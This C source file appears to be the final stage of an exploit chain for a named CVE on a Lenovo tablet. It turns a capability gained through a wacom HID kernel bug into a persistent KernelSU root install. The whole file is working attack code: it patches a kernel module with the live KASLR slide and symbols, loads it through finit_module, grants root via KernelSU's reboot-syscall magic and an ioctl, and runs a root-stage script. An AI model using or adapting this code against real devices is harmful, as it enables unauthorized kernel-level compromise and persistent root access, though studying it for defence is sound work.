/*
 * CVE-2026-99491 Lenovo TB375FC endgame.
 *
 * The wacom HID exploit only grants CAP_SYS_MODULE (plus a few other caps)
 * in the victim child.  This file turns that into a persistent KernelSU
 * install with the same Lenovo flow as the 98260 worker:
 *
 *   - fail closed unless uname -r matches the supported kernel;
 *   - patch the manager-extracted kernelsu.ko for this boot with
 *     ko_patch.c (vermagic, kallsyms VAs, slide);
 *   - the victim child loads it with finit_module(..., "allow_shell=1");
 *   - GRANT_ROOT through the KernelSU reboot magic if su is not yet usable;
 *   - run root_stage.sh (ksud install, feature set, enforcing, manager).
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "lenovo_runtime.h"

#define KSU_MAGIC1 0xdeadbeefU
#define KSU_MAGIC2 0xcafebabeU
#define KSU_IOCTL_GRANT_ROOT 0x4b01UL

extern int ko_patch_cli(int argc, char **argv);
extern unsigned long long g_slide;
extern char **environ;

/* ------------------------------------------------------------- helpers */

static void logf(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    fflush(stdout);
}

static int read_file_all(const char *path, unsigned char **out, size_t *outsz)
{
    int fd = open(path, O_RDONLY);
    struct stat st;
    unsigned char *buf;
    size_t used = 0;

    if (fd < 0)
        return -1;
    if (fstat(fd, &st) != 0 || st.st_size <= 0 || st.st_size > (64 << 20)) {
        close(fd);
        return -1;
    }
    buf = malloc((size_t)st.st_size);
    if (!buf) {
        close(fd);
        return -1;
    }
    while (used < (size_t)st.st_size) {
        ssize_t n = read(fd, buf + used, (size_t)st.st_size - used);
        if (n <= 0)
            break;
        used += (size_t)n;
    }
    close(fd);
    if (used != (size_t)st.st_size) {
        free(buf);
        return -1;
    }
    *out = buf;
    *outsz = used;
    return 0;
}

/* --------------------------------------------------------- KSU plumbing */

static int ksu_grant_root(void)
{
    int fd = -1;
    long rc, g;

    errno = 0;
    rc = syscall(SYS_reboot, KSU_MAGIC1, KSU_MAGIC2, 0, &fd);
    logf("[ksu] grant fd: rc=%ld errno=%d fd=%d\n", rc, errno, fd);
    if (fd < 0)
        return -1;
    errno = 0;
    g = ioctl(fd, KSU_IOCTL_GRANT_ROOT, 0);
    logf("[ksu] GRANT_ROOT rc=%ld errno=%d uid=%d euid=%d\n",
         g, errno, (int)getuid(), (int)geteuid());
    close(fd);
    return (int)g;
}

/* /proc/modules has a live kernelsu module (not just a stale entry). */
static int ksu_module_live(void)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[256];
    int live = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "kernelsu ", 9)) {
            live = 1;
            break;
        }
    }
    fclose(f);
    return live;
}

/* Run a command through the KernelSU su channel (exec /system/bin/su). */
static int ksu_su_cmd(const char *cmd, char *out, size_t outsz)
{
    int pfd[2];
    pid_t p;
    size_t used = 0;
    int st = 0;
    int timed_out = 0;
    struct pollfd pf;

    if (outsz)
        out[0] = 0;
    if (pipe(pfd) < 0)
        return -1;
    p = fork();
    if (p < 0) {
        close(pfd[0]);
        close(pfd[1]);
        return -1;
    }
    if (p == 0) {
        char *const av[] = { (char *)"su", (char *)"-c", (char *)cmd, NULL };

        dup2(pfd[1], STDOUT_FILENO);
        dup2(pfd[1], STDERR_FILENO);
        close(pfd[0]);
        close(pfd[1]);
        execve("/system/bin/su", av, environ);
        _exit(127);
    }
    close(pfd[1]);
    pf.fd = pfd[0];
    pf.events = POLLIN;
    pf.revents = 0;
    if (poll(&pf, 1, 5000) <= 0) {
        timed_out = 1;
    } else {
        ssize_t n;

        while ((n = read(pfd[0], out + used,
                         outsz > used + 1 ? outsz - used - 1 : 0)) > 0) {
            used += (size_t)n;
            if (!outsz || used + 1 >= outsz)
                break;
        }
    }
    close(pfd[0]);
    if (timed_out)
        kill(p, SIGKILL);
    waitpid(p, &st, 0);
    if (outsz)
        out[used < outsz ? used : outsz - 1] = 0;
    if (timed_out)
        return -1;
    if (!WIFEXITED(st) || WEXITSTATUS(st) != 0)
        return -1;
    return 0;
}

static int ksu_run_stage_direct(const char *script)
{
    pid_t p = fork();
    int st = 0;

    if (p < 0)
        return -1;
    if (p == 0) {
        char *const av[] = { (char *)"sh", (char *)script, NULL };

        execve("/system/bin/sh", av, environ);
        _exit(127);
    }
    if (waitpid(p, &st, 0) != p)
        return -1;
    return st;
}

static int ksu_run_stage_su(const char *script)
{
    char cmd[1024];
    pid_t p;
    int st = 0;

    snprintf(cmd, sizeof(cmd), "sh '%s'", script);
    p = fork();
    if (p < 0)
        return -1;
    if (p == 0) {
        char *const av[] = { (char *)"su", (char *)"-c", cmd, NULL };

        execve("/system/bin/su", av, environ);
        _exit(127);
    }
    if (waitpid(p, &st, 0) != p)
        return -1;
    return st;
}

/*
 * Fatal-failure marker for the 99491 path.  Once a kcmp hold has been used,
 * any later failure may leave kernel/cred state behind; write this boot's ID
 * to CVE_PARKED_FILE so run.sh refuses another run until a reboot.
 */
void lenovo_mark_parked(void)
{
    const char *path = getenv("CVE_PARKED_FILE");
    char boot[128];
    FILE *f;
    size_t n;

    if (!path || !*path)
        path = "/data/local/tmp/cve98260/PARKED";
    f = fopen("/proc/sys/kernel/random/boot_id", "r");
    if (!f || !fgets(boot, sizeof(boot), f)) {
        if (f)
            fclose(f);
        puts("[parked] cannot read boot_id");
        return;
    }
    fclose(f);
    n = strlen(boot);
    while (n && (boot[n - 1] == '\n' || boot[n - 1] == '\r'))
        boot[--n] = 0;
    if (!n) {
        puts("[parked] empty boot_id");
        return;
    }
    f = fopen(path, "w");
    if (!f) {
        logf("[parked] cannot write %s: %s\n", path, strerror(errno));
        return;
    }
    fprintf(f, "%s\n", boot);
    fclose(f);
    logf("[parked] fatal failure after kcmp hold; wrote %s\n", path);
    puts("PARKED=1");
}

/* ------------------------------------------------------------ endgame */

/* Patch the manager-extracted kernelsu.ko for this boot.  Runs once. */
int ksu_materialize(void)
{
    struct utsname u;
    const char *ko, *po, *sy, *kr;
    char sbuf[32];
    char *av[7];

    lenovo_profile_init();
    if (uname(&u) != 0) {
        puts("[-] uname failed");
        return -1;
    }
    if (!g_prof.release[0] || strcmp(u.release, g_prof.release) != 0) {
        logf("[-] unsupported kernel: %s (profile %s)\n", u.release,
             g_prof.release[0] ? g_prof.release : "not loaded");
        return -1;
    }
    ko = getenv("CVE_KSU_KO");
    po = getenv("CVE_KSU_PATCHED");
    sy = getenv("CVE_KSU_SYMS");
    kr = getenv("CVE_KREL");
    if (!kr || !*kr)
        kr = g_prof.release;
    if (!ko || !*ko || !po || !*po || !sy || !*sy) {
        puts("[-] KSU env missing (CVE_KSU_KO/PATCHED/SYMS)");
        return -1;
    }
    if (access(ko, R_OK) != 0 || access(sy, R_OK) != 0) {
        logf("[-] missing module or syms: %s %s\n", ko, sy);
        return -1;
    }
    snprintf(sbuf, sizeof(sbuf), "%#llx", g_slide);
    av[0] = (char *)"ko_patch";
    av[1] = (char *)ko;
    av[2] = (char *)po;
    av[3] = (char *)sy;
    av[4] = sbuf;
    av[5] = (char *)kr;
    av[6] = NULL;
    logf("[ksu] ko_patch slide=%s release=%s\n", sbuf, kr);
    if (ko_patch_cli(6, av) != 0) {
        puts("[-] ko_patch failed");
        return -1;
    }
    chmod(po, 0644);
    logf("[ksu] module patched: %s\n", po);
    return 0;
}

/* Called by the capcheck child while it holds CAP_SYS_MODULE. */
int ksu_load_module_child(void)
{
    const char *po = getenv("CVE_KSU_PATCHED");
    int fd;
    long rc;

    if (!po || !*po) {
        puts("[ksu] no patched module");
        return -1;
    }
    fd = open(po, O_RDONLY);
    if (fd < 0) {
        logf("[ksu] open %s: %s\n", po, strerror(errno));
        return -1;
    }
    errno = 0;
    rc = syscall(SYS_finit_module, fd, "allow_shell=1", 0);
    close(fd);
    if (rc == 0) {
        puts("[ksu] finit_module ok (allow_shell=1)");
        return 0;
    }
    logf("[ksu] finit_module rc=%ld errno=%d (%s); trying init_module\n",
         rc, errno, strerror(errno));
    {
        unsigned char *buf = NULL;
        size_t sz = 0;

        if (read_file_all(po, &buf, &sz) == 0) {
            errno = 0;
            rc = syscall(SYS_init_module, buf, sz, "allow_shell=1");
            logf("[ksu] init_module rc=%ld errno=%d (%s)\n",
                 rc, errno, strerror(errno));
            free(buf);
            if (rc == 0) {
                puts("[ksu] init_module ok (allow_shell=1)");
                return 0;
            }
        }
    }
    return -1;
}

/*
 * Parent side: confirm the module is live, get root (GRANT_ROOT if su is
 * not usable yet), run root_stage.sh, restore enforcing and verify.
 */
int ksu_finish(void)
{
    const char *script = getenv("CVE_ROOT_SCRIPT");
    char probe[512];
    int su_ok = 0;
    int st;

    puts("[ksu] waiting for kernelsu module");
    for (int i = 0; i < 50 && !ksu_module_live(); i++)
        usleep(100000);
    if (!ksu_module_live()) {
        puts("[-] kernelsu is not live in /proc/modules");
        puts("ROOT FAIL");
        return 1;
    }
    puts("[ksu] kernelsu module live");

    for (int i = 0; i < 20; i++) {
        probe[0] = 0;
        if (ksu_su_cmd("id", probe, sizeof(probe)) == 0 &&
            strstr(probe, "uid=0")) {
            su_ok = 1;
            break;
        }
        usleep(200000);
    }
    if (su_ok) {
        probe[strcspn(probe, "\r\n")] = 0;
        logf("[ksu] su usable: %s\n", probe);
    } else {
        puts("[ksu] su not usable yet; GRANT_ROOT bootstrap");
        if (ksu_grant_root() != 0 || geteuid() != 0) {
            puts("[-] GRANT_ROOT failed");
            puts("ROOT FAIL");
            return 1;
        }
        logf("[ksu] KSU root (euid=%d), running root_stage\n", (int)geteuid());
    }

    if (!script || !*script) {
        puts("[-] CVE_ROOT_SCRIPT not set");
        puts("ROOT FAIL");
        return 1;
    }
    if (geteuid() == 0)
        st = ksu_run_stage_direct(script);
    else
        st = ksu_run_stage_su(script);
    logf("[ksu] root_stage status=%#x\n", st);
    if (st != 0) {
        puts("[-] root_stage failed; check /data/adb/ksud and root_stage.log");
        puts("ROOT FAIL");
        return 1;
    }

    probe[0] = 0;
    if (ksu_su_cmd("echo 1 > /sys/fs/selinux/enforce", probe,
                   sizeof(probe)) == 0)
        puts("[ksu] selinux enforcing restored");
    else
        puts("[!] selinux enforcing restore failed");

    probe[0] = 0;
    if (ksu_su_cmd("id", probe, sizeof(probe)) == 0) {
        probe[strcspn(probe, "\r\n")] = 0;
        logf("[ksu] su -c id: %s\n", probe);
    }
    puts("ROOT DONE");
    return 0;
}
